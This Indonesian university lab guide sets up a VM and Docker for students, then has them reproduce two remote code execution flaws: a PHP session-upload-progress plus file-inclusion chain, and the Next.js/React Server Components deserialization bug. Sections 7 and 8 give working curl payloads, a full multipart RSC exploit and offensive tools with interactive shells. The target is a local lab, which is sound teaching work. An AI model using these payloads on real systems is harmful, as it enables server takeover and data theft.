# Panduan Mulai dari Nol — VMware / VirtualBox → Docker → Tugas Pertemuan 9

**Untuk:** Mahasiswa yang belum punya Docker/Linux dan ingin mengerjakan tugas dari komputer kosong.  
**Output akhir:** Kedua lab (`php2shell`, `react2shell`) berjalan di dalam VM, bukti terekumpul, dan lembar jawaban siap dikumpulkan.  
**Estimasi:** 2–3 jam termasuk unduh ISO & image Docker (butuh internet).

---

## ⚡ Ringkasan 1 menit (untuk yang sudah paham)

Setelah ZIP diekstrak di dalam VM Ubuntu, cukup 3 perintah:

```bash
cd ~/tugas-9-paket-mahasiswa
bash install.sh --all            # install Docker + jalankan Lab 1 & 2 sekaligus
```

Tersedia juga flag:

| Flag | Fungsi |
|---|---|
| `--lab-1` | Hanya Lab 1 (php2shell, port 8090) |
| `--lab-2` | Hanya Lab 2 (react2shell, port 3005) |
| `--all` | Kedua lab (default bila tidak ada flag) |
| `--force` | **Reset & reinstall**: hapus container/volume/image lab, rebuild tanpa cache, install ulang dependency |
| `--no-test` | Jalankan container saja, tanpa uji otomatis |
| `--down` | **Matikan/hapus SEMUA container lab** (`docker compose down -v`) |
| `--help` | Tampilkan bantuan |

Contoh:
- `bash install.sh --lab-2 --force` = reset lalu jalankan ulang Lab 2 saja.
- `bash install.sh --down` = matikan Lab 1 & Lab 2 sekaligus (cepat, tanpa install ulang dependency).  
Setelah selesai, buka `LEMBAR-JAWABAN.md`, isi, lalu ikuti panduan lengkap di bawah untuk mengerjakan tugasnya.

---

## 0. Alur kerja singkat

```
[Komputer fisik / Host]
   │  pasang VMware Workstation atau VirtualBox
   ▼
[VM Ubuntu 24.04 LTS]  <-- 2 vCPU, 4 GB RAM, 40 GB disk, NAT
   │  jalankan install.sh (Docker + Compose + Lab 1 & 2)
   ▼
[Docker di dalam VM]
   ├── container tugas9-php2shell   -> http://127.0.0.1:8090
   └── container tugas9-react2shell -> http://127.0.0.1:3005
   │  uji otomatis & evidence dibuat sendiri
   ▼
[evidence/ + LEMBAR-JAWABAN.md] -> zip -> dikumpulkan
```

> **Penting:** Akses `127.0.0.1` di panduan ini berarti **alamat di dalam VM**, bukan di komputer fisik. Cara paling mudah: buka browser **di dalam VM** (Firefox/Chromium). Jika ingin membuka dari browser host, lihat §12 "Port forwarding".

---

## 1. Kebutuhan yang harus disiapkan

| Item | Minimum | Disarankan |
|---|---|---|
| CPU host | Mendukung virtualisasi (Intel VT-x / AMD-V), aktif di BIOS/UEFI | 4 core |
| RAM host | 8 GB | 16 GB |
| Disk bebas | 30 GB | 50 GB |
| Sistem operasi host | Windows 10/11, Linux, atau macOS | — |
| Internet | Ya (unduh ISO, image Docker, paket npm) | Koneksi stabil |
| Paket tugas | `tugas-9-paket-mahasiswa.zip` dari dosen | — |

Cek dukungan virtualisasi:

- **Windows:** buka Task Manager → Performance → CPU → lihat "Virtualization: Enabled".
- **Linux:** `egrep -c '(vmx|svm)' /proc/cpuinfo` → hasil `> 0`.
- **macOS (Intel):** `sysctl -a | grep -E 'machdep.cpu.features|VMX'`. Apple Silicon (M1/M2/M3) gunakan VMware Fusion atau VirtualBox versi terbaru dengan dukungan ARM.

Jika hasilnya `0`, masuk BIOS/UEFI saat boot dan aktifkan **Intel Virtualization Technology / VT-x / SVM / AMD-V**, simpan, reboot.

---

## 2. Opsi A — VMware Workstation (Windows / Linux)

1. Unduh:
   - VMware Workstation **Pro** (gratis untuk pemakaian pribadi): <https://www.vmware.com/products/workstation-pro.html>
   - Atau **Workstation Player 17.x**: <https://www.vmware.com/products/workstation-player.html>
2. Jalankan installer sebagai Administrator → Next → pilih "Enhanced virtualization" bila ditawarkan → Install → **Restart**.
3. Unduh ISO Ubuntu 24.04 LTS Desktop: <https://ubuntu.com/download/desktop> (file `ubuntu-24.04-desktop-amd64.iso`, ± 3 GB). Alternatif lebih ringan: Ubuntu 22.04 LTS.
4. Buka VMware → **Create a New Virtual Machine**:
   - Typical → "Installer disc image file (iso)" → pilih ISO Ubuntu.
   - Nama: `Tugas9-Lab`; lokasi: folder dengan ruang cukup.
   - Password user (contoh: user `mahasiswa`, password `mahasiswa123`).
   - Disk size: **40 GB**, pilih **Store virtual disk as a single file** (opsional).
   - Klik **Customize Hardware** sebelum finish:
     - Memory: **4096 MB**
     - Processors: **2 cores** (centang "Virtualize Intel VT-x/EPT" **tidak perlu** untuk tugas ini)
     - Network Adapter: **NAT** (default)
     - Display: akselerasi 3D opsional, matikan saja agar ringan.
5. Finish → VM menyala → ikuti instalasi Ubuntu (lihat §4).

> Di VMware, fitur shared folder: **VM → Settings → Options → Shared Folders → Always enabled → Add** pilih folder paket. Di dalam VM file ada di `/mnt/hgfs/<nama-folder>`. Jika tidak muncul: `sudo apt install -y open-vm-tools open-vm-tools-desktop && sudo reboot`.

---

## 3. Opsi B — Oracle VirtualBox 7 (Windows / Linux / macOS)

1. Unduh VirtualBox 7.x: <https://www.virtualbox.org/wiki/Downloads> (pilih sesuai host, mis. `VirtualBox-7.0.x-...exe` untuk Windows).
2. Unduh **Oracle VM VirtualBox Extension Pack** di halaman yang sama (file `.vbox-extpack`), klik 2x setelah VirtualBox terpasang → pilih **Install/agree**.
3. Unduh ISO Ubuntu 24.04 LTS (link di §2).
4. Buka VirtualBox → **New**:
   - Name: `Tugas9-Lab`; Type: **Linux**; Version: **Ubuntu (64-bit)**.
   - Memory size: **4096 MB**; Processors: **2 CPU**.
   - Hard disk: **Create a virtual hard disk now** → VDI → **Dynamically allocated** → **40 GB**.
5. Pilih VM → **Settings → Storage** → Optical Drive → pilih ISO Ubuntu → **OK**.
6. Settings → **Network → Adapter 1**: **Bridged** atau **NAT** (NAT lebih aman & cukup). Centang **Enable Network Adapter**.
7. Start VM → ikuti instalasi Ubuntu (lihat §4).

> Shared folder di VirtualBox: **Devices → Shared Folders → Shared Folders Settings → Add**, pilih folder paket, centang **Auto-mount** dan **Make Permanent**. Di dalam VM biasanya ada di `/media/sf_<nama>`; jika permission denied: `sudo usermod -aG vboxsf $USER` lalu **logout/login** atau reboot. Guest additions: **Devices → Insert Guest Additions CD image**, jalankan `sudo sh /media/cdrom/VBoxLinuxAdditions.run`, reboot.

---

## 4. Instalasi Ubuntu di dalam VM (umum, berlaku untuk VMware & VirtualBox)

1. Saat boot dari ISO, pilih **Install Ubuntu** → keyboard layout pilih **English (US)**.
2. Pilih **Normal installation** → centang **Download updates while installing** (butuh internet) → **Continue**.
3. Pilih **Erase disk and install Ubuntu** → ini hanya menghapus **disk virtual**, bukan disk komputer fisik → **Install Now** → **Continue**.
4. Isi timezone (mis. **Asia/Jakarta**), lalu buat akun:
   - Name: `Mahasiswa`
   - Username: `mahasiswa`
   - Computer name: `tugas9-vm`
   - Password: bebas, tapi ingat (dipakai untuk `sudo`).
5. Tunggu selesai → klik **Restart Now** → saat diminta, **hapus ISO** dari drive optik (VMware: VM → Settings → CD/DVD → disconnect; VirtualBox: Devices → Optical Drives → Remove disk) lalu tekan Enter.
6. Login, lalu buka terminal (`Ctrl+Alt+T`) dan jalankan:

```bash
sudo apt update && sudo apt upgrade -y
```

### Tambahan sesuai hypervisor

```bash
# VMware
sudo apt install -y open-vm-tools open-vm-tools-desktop

# VirtualBox (setelah Insert Guest Additions CD image)
sudo apt install -y build-essential dkms
sudo sh /media/cdrom/VBoxLinuxAdditions.run   # sesuaikan path CD

sudo reboot
```

Cek jaringan & alamat IP VM:

```bash
hostname -I
ping -c 3 8.8.8.8
curl -s -o /dev/null -w '%{http_code}\n' https://ubuntu.com   # harus 200
```

---

## 5. Memindahkan paket tugas ke dalam VM

Pilih **salah satu** cara berikut.

### Cara 1 — Shared folder (paling mudah)
Letakkan `tugas-9-paket-mahasiswa.zip` di folder yang sudah di-share (lihat catatan di §2/§3). Di VM:

```bash
# VMware
cp /mnt/hgfs/<nama-folder>/tugas-9-paket-mahasiswa.zip ~/

# VirtualBox
cp /media/sf_<nama-folder>/tugas-9-paket-mahasiswa.zip ~/
```

### Cara 2 — SCP dari komputer fisik
Cek IP VM dengan `hostname -I` (mis. `192.168.175.177`). Dari **host** (PowerShell / Terminal):

```bash
scp tugas-9-paket-mahasiswa.zip mahasiswa@192.168.175.177:~/
```

Pastikan VM dapat di-PING dari host. Jika tidak, ganti Network Adapter ke **Bridged Adapter** di pengaturan VM.

### Cara 3 — Drag & drop
Aktifkan guest tools/open-vm-tools, lalu tarik file ZIP dari host ke Desktop VM.

### Ekstrak paket

```bash
cd ~
unzip tugas-9-paket-mahasiswa.zip
cd tugas-9-paket-mahasiswa
ls -la
```

Isi paket:

```
tugas-9-paket-mahasiswa/
├── BACA-DULU.txt
├── PANDUAN-MULAI-DARI-NOL.md / .pdf   <- panduan ini
├── install.sh                         <- installer + jalankan lab (flag --lab-1/--lab-2/--all/--force)
├── LEMBAR-JAWABAN.md                  <- template jawaban
├── SHA256SUMS                         <- cek integritas paket
├── tugas-pertemuan-9.md / .pdf        <- lembar tugas
└── tugas-9/                           <- docker compose + evidence
```

Cek integritas (opsional):

```bash
sha256sum -c SHA256SUMS
```

---

## 6. Install otomatis (`install.sh`) — jalankan sekali

Satu script sudah **include semuanya**: Docker Engine, Compose plugin, buildx, `git`, `curl`, `unzip`, `python3-requests`, grup `docker`, lalu membangun container lab dan menjalankan uji otomatis.

```bash
cd ~/tugas-9-paket-mahasiswa
bash install.sh --all
```

Kalau hanya mau satu lab, atau mau reset total:

```bash
bash install.sh --lab-1        # hanya php2shell (:8090)
bash install.sh --lab-2        # hanya react2shell (:3005)
bash install.sh --force        # reset container/volume/image + install ulang + rebuild
bash install.sh --lab-2 --force # contoh gabungan flag
bash install.sh --help         # daftar semua flag
```

**Cara membaca output:** setiap baris ditandai `[OK]`, `[..]`, `[!]`, atau `[FAIL]`.

| Penanda | Arti |
|---|---|
| `[..]` | sedang berjalan (jangan dulu tutup terminal) |
| `[OK]` | langkah berhasil |
| `[!]` | peringatan, masih bisa dilanjutkan |
| `[FAIL]` | gagal — baca pesannya, biasanya koneksi internet atau hak akses |

Contoh yang **berhasil**:

```
[OK]   Docker terpasang: Docker version 29.1.3
[OK]   docker compose OK
[OK]   LAB 1 php2shell siap di http://127.0.0.1:8090/
[OK]   BUKTI OK -> RCE CONFIRMED
[OK]   LAB 2 react2shell siap di http://127.0.0.1:3005/
[OK]   BUKTI OK -> uid=0(root)
```

Jika muncul `[!] hak docker belum aktif`, **logout lalu login lagi** (atau `sudo reboot`) lalu ulangi `bash install.sh --all`. Script juga otomatis memakai `sudo docker` sementara supaya tetap bisa jalan.

> Sumber Docker: script mencoba `sudo apt install docker.io` dulu; bila gagal memakai installer resmi `https://get.docker.com`. Keduanya butuh internet.

### Verifikasi manual (opsional)

```bash
docker --version && docker compose version
python3 -c "import requests; print('requests', requests.__version__)"
docker ps --format 'table {{.Names}}\t{{.Status}}\t{{.Ports}}'
```

---

## 7. Praktikum Lab A — php2shell (CVE-2026-109619)

Vuln: **session upload progress poisoning + LFI → RCE/shell** di PHP 8.4.26 (sebelum fix 8.4.27).  
Bukan form upload backdoor / p0wny-shell.  
Tool: [`4nuxd/php2shell`](https://github.com/4nuxd/php2shell) → `tools/php2shell.py`.

### 7.1 Siapkan container

```bash
cd ~/tugas-9-paket-mahasiswa
bash install.sh --lab-1
# atau manual:
cd tugas-9/php2shell && docker compose up -d --build && docker compose ps
```

Status harus **Up**. Alamat yang dipakai:

- `http://127.0.0.1:8090/` → halaman lab (teks saja)
- `http://127.0.0.1:8090/debug.php` → recon konfigurasi PHP
- `http://127.0.0.1:8090/view.php?file=...` → endpoint LFI
- `view.php` dipakai untuk **dua hal**: POST multipart (RFC1867) + GET `?file=` (LFI). **Tidak ada `upload.php` / form upload.**

### 7.2 Reproduksi MANUAL dengan `curl` (langkah demi langkah)

Semua perintah dijalankan di terminal VM. Definisikan dulu:

```bash
B=http://127.0.0.1:8090
printf 'AAAA' > /tmp/dummy.bin
SID=$(python3 -c 'import random,string; print("".join(random.choices(string.ascii_lowercase+string.digits,k=26)))')
PAYLOAD='<!--p2s:s--><?php echo shell_exec("id"); ?><!--p2s:e-->'
SESS="/var/lib/php/sessions/sess_$SID"
```

> **Catatan curl:** field payload pakai `--form-string` (bukan `-F`) agar karakter `<?php` / `=` tidak di-parse khusus curl. Bagian file wajib file nyata (bukan `/dev/null`).

**Langkah 1 — pastikan endpoint terjangkau**

```bash
curl -s -o /dev/null -w 'GET /         -> %{http_code}\n' $B/
curl -s -o /dev/null -w 'GET /debug.php-> %{http_code}\n' $B/debug.php
curl -s "$B/debug.php"
```

Output debug (kunci):

```
PHP: 8.4.26
upload_progress.enabled: 1
upload_progress.cleanup: 
save_path: /var/lib/php/sessions
Session dir writable: YES
```

**Langkah 2 — LFI baca file (tanpa RCE dulu)**

```bash
curl -s "$B/view.php?file=/etc/hostname"
```

Output: hostname container (mis. `d12a668e8bd3`).

**Langkah 3 — injeksi payload via session upload progress** (inti CVE)

```bash
curl -s -X POST "$B/view.php" \
  -H "Cookie: PHPSESSID=$SID" \
  --form-string "PHP_SESSION_UPLOAD_PROGRESS=$PAYLOAD" \
  --form "file=@/tmp/dummy.bin;filename=dummy.bin"
```

Output: `ok`  
PHP menulis field `PHP_SESSION_UPLOAD_PROGRESS` ke `/var/lib/php/sessions/sess_$SID` karena `session.upload_progress.cleanup = Off`.

**Langkah 4 — LFI eksekusi payload → RCE `id`**

```bash
curl -s "$B/view.php?file=$SESS"
```

Output mengandung: `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

**Langkah 5 — perintah lain (ganti payload, tetap base64 agar aman di shell)**

```bash
for CMD in 'whoami' 'pwd' 'uname -a' 'head -3 /etc/passwd'; do
  SID=$(python3 -c 'import random,string; print("".join(random.choices(string.ascii_lowercase+string.digits,k=26)))')
  B64=$(printf '%s' "$CMD" | base64 -w0)
  PAYLOAD="<!--p2s:s--><?php echo shell_exec(base64_decode('$B64')); ?><!--p2s:e-->"
  curl -s -X POST "$B/view.php" -H "Cookie: PHPSESSID=$SID" \
    --form-string "PHP_SESSION_UPLOAD_PROGRESS=$PAYLOAD" \
    --form "file=@/tmp/dummy.bin;filename=dummy.bin" >/dev/null
  echo "---------- CMD: $CMD"
  curl -s "$B/view.php?file=/var/lib/php/sessions/sess_$SID"
  echo
done
```

Output: `www-data` · `/var/www/html` · `Linux <id-container> ... x86_64 GNU/Linux` · baris `/etc/passwd`.

> **Cara kerja singkat:** saat parse multipart, handler `session.upload_progress` menyimpan nilai field `PHP_SESSION_UPLOAD_PROGRESS` (yang berisi kode PHP) ke file session **sebelum** script berjalan, dan file itu tidak dibersihkan (`cleanup=Off`). `view.php` lalu `include` path sembarang (`file=`), sehingga `<?php ... ?>` di dalam file session dieksekusi → RCE tanpa pernah meng-upload webshell (`CWE-98` + session upload progress).

### 7.3 Reproduksi dengan TOOL (`php2shell.py`)

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/php2shell

> **Target URL:** kalau perintah dijalankan **di dalam VM**, pakai `http://127.0.0.1:8090`.  
> Kalau dijalankan **dari komputer fisik / host** yang mengakses VM lewat jaringan, ganti ke IP VM, mis. `http://192.168.175.175:8090` (cek IP VM dengan `hostname -I`).

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/php2shell/tools

# 1) probe CVE-2026-109619 -> lapor VULNERABLE + jalankan id via __wakeup()
python3 php2shell.py cve109619 -t http://127.0.0.1:8090/ -c 'id'

# 2) recon saja (tanpa RCE)
python3 php2shell.py exploit -t http://127.0.0.1:8090 --check

# 3) RCE: eksekusi id -> RCE CONFIRMED
python3 php2shell.py exploit -t http://127.0.0.1:8090/ -c 'id'

# 4) RCE: perintah lain
python3 php2shell.py exploit -t http://127.0.0.1:8090/ -c 'whoami && pwd && uname -a'

# 5) bulk scan (jawab n saat prompt open shell agar non-interaktif)
printf 'n\n' | python3 php2shell.py scan --urls http://127.0.0.1:8090

# 6) shell interaktif post-exploitation (opsional)
python3 php2shell.py shell -t http://127.0.0.1:8090/ --auto-escalate
```

Dalam shell interaktif: `id`, `whoami`, `pwd`, `uname -a`, `ls -la`, `cd /tmp`, lalu `exit`.

> **Tentang modul `uaf`:** `python3 php2shell.py uaf -t ...` itu **crash probe** (mengirim multipart rusak dan menebak apakah worker crash). Di Apache mod_php request rusak **tidak** membuat worker crash, jadi modul ini wajar melaporkan `PATCHED` / `No crashes detected` **walaupun target sebenarnya rentan**. Ini **bukan** indikasi patch dan bukan modul RCE. Untuk membuktikan kerentanan pakai `cve109619`, `exploit`, atau `scan` di atas.

Uji otomatis sekali jalan:

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/php2shell
./test-php2shell.sh
cat evidence/php2shell-hasil-uji.txt
```

Output kunci:

| Modul | Output kunci |
|---|---|
| `cve109619` | `VULNERABLE`, `__wakeup() ran PRE-RINIT`, `uid=33(www-data)` |
| `exploit` | `RCE CONFIRMED`, `uid=33(www-data)` |
| `scan` | tabel `VULNERABLE`, `1 of 1 targets vulnerable` |
| `uaf` | `PATCHED` / `No crashes detected` — **normal**, bukan bukti patch |

### 7.4 Bukti Lab A

| Bukti | Lokasi / aksi |
|---|---|
| Log uji | `evidence/php2shell-hasil-uji.txt` |
| Screenshot | terminal `php2shell.py exploit` setelah `id` → `bukti/lab-a-exploit.png` |
| Output kunci | `RCE CONFIRMED`, `uid=33(www-data)`, scan `VULNERABLE` |

---

## 8. Praktikum Lab B — react2shell

### 8.1 Siapkan container

```bash
cd ~/tugas-9-paket-mahasiswa
bash install.sh --lab-2
# atau manual:
cd tugas-9/react2shell && docker compose up -d --build
for i in $(seq 1 60); do curl -sf http://127.0.0.1:3005/ >/dev/null && { echo READY; break; }; sleep 1; done
```

Buka <http://127.0.0.1:3005/> → tampil "React2Shell LAB". Target versi: Next.js 15.5.6 + React 19.2.0.

> **Target URL:** pakai `http://127.0.0.1:3005/` kalau perintah dijalankan **di dalam VM**. Kalau dari **host/komputer fisik** yang mengakses VM lewat jaringan, ganti ke IP VM, mis. `http://192.168.175.175:3005/` (cek dengan `hostname -I` di VM).

### 8.2 Reproduksi MANUAL dengan `curl`

**Struktur request** (sama persis dengan yang dikirim tool):

| Header | Nilai |
|---|---|
| `Next-Action` | `x` (memaksa Next.js memproses Server Action) |
| `X-Nextjs-Request-Id` | `b5dce965` (bebas, asal ada) |
| `Content-Type` | `multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad` |
| Body | 3 bagian: `0` (objek RSC berisi `_response._prefix` = payload JS), `1` (`"$@0"`), `2` (`[]`) |

Payload JS yang disisipkan (inti CVE-2025-55182):

```js
var res=process.mainModule.require('child_process').execSync('id',{'timeout':5000}).toString('base64');
throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});
```

Output RCE dikirim balik sebagai **base64** di header `X-Action-Redirect: /login?a=<base64>;307`.

**Langkah 1 — jalankan payload curl (siap pakai)**

Script `manual-rce.sh` sudah disertakan dan sudah diuji:

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/react2shell
./manual-rce.sh "id"                     # perintah 1
./manual-rce.sh "whoami"
./manual-rce.sh "cat /etc/hostname"
```

Output contoh:

```
    HTTP/1.1 303 See Other
    x-action-redirect: /login?a=dWlkPTAocm9vdCkg...;push
uid=0(root) gid=0(root) groups=0(root),0(root),...
```

**Langkah 2 — buat payload sendiri (dari nol, agar paham)**

Salin blok berikut ke terminal VM (ini isi `manual-rce.sh`, ditampilkan utuh supaya terlihat prosesnya):

```bash
CMD='id'
TARGET=http://127.0.0.1:3005/

# (1) kode JS yang akan dieksekusi Node; CMD disisipkan lewat penggantian teks
PREFIX=$(cat <<'PAY'
var res=process.mainModule.require('child_process').execSync('CMDHERE',{'timeout':5000}).toString('base64');throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});
PAY
)
PREFIX=${PREFIX/CMDHERE/$CMD}

# (2) objek RSC bagian "0" yang memanipulasi _response._prefix
PART0='{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"'"$PREFIX"'","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'

# (3) body multipart: pemisah = "--" + boundary, penutup = "--" + boundary + "--"
B='----WebKitFormBoundaryx8jO2oVc6SWP3Sad'
BB="--$B"
BODY=$(printf '%s\r\nContent-Disposition: form-data; name="0"\r\n\r\n%s\r\n%s\r\nContent-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n%s\r\nContent-Disposition: form-data; name="2"\r\n\r\n[]\r\n%s--' \
  "$BB" "$PART0" "$BB" "$BB" "$BB")

# (4) kirim, baca header, decode base64
curl -s -D - -o /dev/null -X POST "$TARGET" \
  -H 'Next-Action: x' \
  -H 'X-Nextjs-Request-Id: b5dce965' \
  -H 'X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9' \
  -H "Content-Type: multipart/form-data; boundary=$B" \
  --data-binary "$BODY" | tr -d '\r' \
  | grep -iE '^(HTTP/|x-action-redirect)'
```

**Langkah 3 — decode hasilnya** (copy header `x-action-redirect` tadi):

```bash
echo 'dWlkPTAocm9vdCkgZ2lkPTAocm9vdCkgZ3JvdXBzPTAocm9vdCksMChyb290KSwxKGJpbiksMihkYWVtb24pLDMoc3lzKSw0KGFkbSksNihkaXNrKSwxMCh3aGVlbCksMTEoZmxvcHB5KSwyMChkaWFsb3V0KSwyNih0YXBlKSwyNyh2aWRlbykK' \
  | base64 -d
```

Output: `uid=0(root) gid=0(root) groups=0(root),0(root),...`

> **Cara kerja singkat:** objek `$1:__proto__:then` + `$B1337` membuat React Flight memanggil `_formData.get` yang menuju `constructor.constructor` (fungsi global JS), lalu `child_process.execSync()` dieksekusi di proses Next.js. Hasilnya dibungkus `NEXT_REDIRECT;push;/login?a=<base64>;307;` sehingga muncul di header redirect — dan itulah yang dibaca tool.

### 8.3 Reproduksi dengan TOOL (`react2shell.py`)

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/react2shell/tools
python3 react2shell.py -u http://127.0.0.1:3005/
# dari host: python3 react2shell.py -u http://192.168.175.175:3005/
```

Ketik satu per satu di prompt `ubuntu@target:/app$`:

```
id
whoami
pwd
uname -a
cat /etc/os-release | head -3
ls -la /app
.download /etc/hostname evidence/downloaded/hostname.txt
.save
.exit
```

Atau semua sekaligus (dari folder `react2shell`, bukan `tools`):

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/react2shell
./test-react2shell.sh http://127.0.0.1:3005/
# dari host: ./test-react2shell.sh http://192.168.175.175:3005/
cat evidence/react2shell-hasil-uji.txt
```

Manual via `curl` tanpa tool (dari folder `react2shell`):

```bash
./manual-rce.sh "id"            http://127.0.0.1:3005/
./manual-rce.sh "whoami"        http://127.0.0.1:3005/
./manual-rce.sh "cat /etc/hostname" http://127.0.0.1:3005/
# dari host: ganti argumen kedua ke http://192.168.175.175:3005/
```

Output kunci:

| Perintah | Output |
|---|---|
| `id` | `uid=0(root) gid=0(root) ...` |
| `whoami` | `root` |
| `pwd` | `/app` |
| `cat /etc/os-release` | `NAME="Alpine Linux"`, `VERSION_ID=3.24.2` |
| `.download /etc/hostname` | `[+] Downloaded ... Size: 13 bytes` |
| Akhir | `[+] Shell session ended` |

### 8.4 Bukti Lab B

| Bukti | Lokasi / aksi |
|---|---|
| Log uji | `evidence/react2shell-hasil-uji.txt` |
| File hasil download | `evidence/downloaded/hostname.txt` |
| Screenshot | sesi `react2shell.py` setelah `id` → `bukti/lab-b-react2shell.png` |
| Output kunci | `uid=0(root)`, `pwd=/app`, download 13 byte |

---

## 9. Mengerjakan & mengumpulkan tugas

1. Salin template jawaban ke folder kerja Anda:

   ```bash
   mkdir -p bukti
   cp LEMBAR-JAWABAN.md LEMBAR-JAWABAN-<NIM>.md
   ```

2. Isi **LEMBAR-JAWABAN-<NIM>.md**:
   - identitas & spesifikasi VM,
   - output `docker compose ps` kedua lab,
   - tabel hasil perintah Lab A & Lab B (salin output asli, jangan mengarang),
   - daftar screenshot,
   - jawaban **5 pertanyaan pengamanan** (lihat `tugas-pertemuan-9.pdf` bagian 8),
   - checksum evidence, kendala & solusi.

3. Buat arsip pengumpulan:

   ```bash
   zip -r tugas-9-<NIM>.zip \
     LEMBAR-JAWABAN-<NIM>.md \
     bukti \
     tugas-9/php2shell/evidence \
     tugas-9/react2shell/evidence
   sha256sum tugas-9-<NIM>.zip
   ```

4. Kumpulkan: **`tugas-9-<NIM>.zip`** + file PDF lembar tugas (bila diminta) sesuai kanal yang ditentukan dosen.

> Rubrik penilaian ada di `tugas-pertemuan-9.pdf` bagian 7: container (20), bukti php2shell (20), bukti react2shell (25), playbook/output (15), jawaban pengamanan (20).

---

## 10. Bersihkan setelah selesai

```bash
cd ~/tugas-9-paket-mahasiswa/tugas-9/php2shell && docker compose down
cd ../react2shell && docker compose down -v
```

Jangan hapus folder `evidence/` sebelum ZIP dibuat. Matikan VM lewat menu guest **Power Off** (bukan langsung tugas power, agar disk virtual tidak korup).

---

## 11. Troubleshooting khusus VM

| Masalah | Penyebab | Solusi |
|---|---|---|
| VM tidak boot / "VT-x not available" | Virtualisasi mati di BIOS atau fitur Windows Hyper-V mengunci VT-x | Aktifkan VT-x/AMD-V di BIOS; di Windows matikan Hyper-V: `bcdedit /set hypervisorlaunchtype off` lalu reboot (atau pakai VirtualBox/VMware yang kompatibel) |
| Ubuntu sangat lambat | RAM < 2 GB atau 3D acceleration aktif | Naikkan ke 4 GB, matikan 3D acceleration |
| Tidak ada internet di VM | Adapter NAS/Bridged salah, atau host pakai proxy | Cek `ip a`, `ping 8.8.8.8`; coba ganti NAT ↔ Bridged; periksa settings proxy host |
| `curl ubuntu.com` gagal tapi `ping` jalan | DNS | `sudo nano /etc/resolv.conf` → `nameserver 8.8.8.8`, atau `sudo systemd-resolve --set-dns=8.8.8.8` |
| Shared folder kosong | Guest tools belum aktif / user bukan grup `vboxsf` | VMware: `sudo apt install open-vm-tools && sudo reboot`; VBox: `sudo usermod -aG vboxsf $USER` lalu logout/login |
| `permission denied` saat `docker ps` | User belum login ulang setelah masuk grup docker | Logout/login atau reboot VM; alternatif sementara `sudo docker ...` |
| `port is already allocated` | Port 8090/3005 bentrok | Ubah mapping di compose, mis. `"8091:80"` dan `"3006:3000"`; sesuaikan URL |
| `Error: 'requests' library required` | `requests` belum ada | `sudo apt install -y python3-requests` (jangan `pip3 install` langsung di Ubuntu 24.04 tanpa venv karena PEP 668) |
| `npm install` gagal / timeout | Koneksi ke registry npm lambat | Ulangi `docker compose build`; opsional set `npm config set registry https://registry.npmmirror.com` |
| `[!] No output in response (Status: 500)` | Target sudah ter-patch atau server belum siap | Tunggu HTTP 200; cek `docker compose exec nextjs-vuln npm ls next react` → harus `15.5.6` & `19.2.0` |
| `sudo: not found` saat `.root` | Alpine tidak punya sudo & container sudah root | Abaikan; di lab ini identitas sudah `uid=0(root)` |
| Browser host tidak bisa buka `127.0.0.1:8090` VM | `127.0.0.1` merujuk ke host, bukan VM | Pakai browser **di dalam VM**, atau forwarding: VBox `VBoxManage modifyvm "Tugas9-Lab" --natpf1 "php,tcp,,8090,,8090"` (ulangi untuk 3005). VMware: **VM → Settings → Network Adapter → Port Forwarding** atau pakai IP VM `http://<IP-VM>:8090` |

---

## 12. Checklist sebelum mengumpulkan

- [ ] VMware/VirtualBox terpasang, VM Ubuntu berjalan, internet OK.
- [ ] `bash install.sh --all` selesai; penanda `[OK] BUKTI OK -> RCE CONFIRMED` dan `uid=0(root)` muncul.
- [ ] `docker compose ps` menunjukkan **dua container Up**.
- [ ] Lab A: exploit `RCE CONFIRMED` + `id` = `www-data`, scan `VULNERABLE`.
- [ ] Lab B: `id` = `root`, `.download` menghasilkan file 13 byte.
- [ ] Minimal 2 screenshot tersimpan di `bukti/`.
- [ ] `LEMBAR-JAWABAN-<NIM>.md` lengkap dengan 5 jawaban pengamanan.
- [ ] `sha256sum` evidence dicatat.
- [ ] ZIP final dibuat & dicek (`unzip -t tugas-9-<NIM>.zip`).
- [ ] Container dimatikan (`docker compose down`) setelah ZIP dibuat.

---

## 13. Etika & keamanan

Seluruh target adalah container Docker **milik sendiri** di `127.0.0.1`. Dilarang memindai/mengeksploitasi sistem orang lain tanpa izin tertulis. Tool dalam paket ini sengaja rentan dan **hanya untuk laboratorium**; jangan pernah di-expose ke internet (jangan pakai `ports: "0.0.0.0:8090"` di lingkungan publik, dan jangan `docker compose up` di server produksi). Setiap temuan wajib disertai rekomendasi perbaikan (patch/hardening) di lembar jawaban.
